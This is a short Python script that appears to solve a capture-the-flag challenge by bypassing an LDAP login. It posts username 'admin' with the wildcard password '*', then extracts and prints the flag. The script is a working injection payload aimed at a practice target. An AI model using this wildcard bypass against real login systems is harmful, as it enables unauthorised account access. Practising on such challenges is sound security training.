#!/usr/bin/env python3
import argparse
import re
import sys

import requests

TARGET = "http://challenges.ringzer0ctf.com:10124/"


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", required=True)
    args = parser.parse_args()

    r = requests.post(
        TARGET,
        data={"username": "admin", "password": "*"},
        timeout=10,
    )
    r.raise_for_status()
    m = re.search(r"FLAG-[A-Za-z0-9_@{}:;.,+/=\-]+", r.text)
    if not m:
        print(f"NONCE={args.nonce}")
        print("NO_FLAG")
        return 1

    flag = m.group(0)
    if "Welcome to the LDAP World!" not in r.text:
        print(f"NONCE={args.nonce}")
        print(f"FLAG={flag}")
        print("WARN=flag found without expected LDAP success banner")
        return 2

    print(f"NONCE={args.nonce}")
    print(f"FLAG={flag}")
    print("METHOD=POST username=admin password=*")
    return 0


if __name__ == "__main__":
    sys.exit(main())
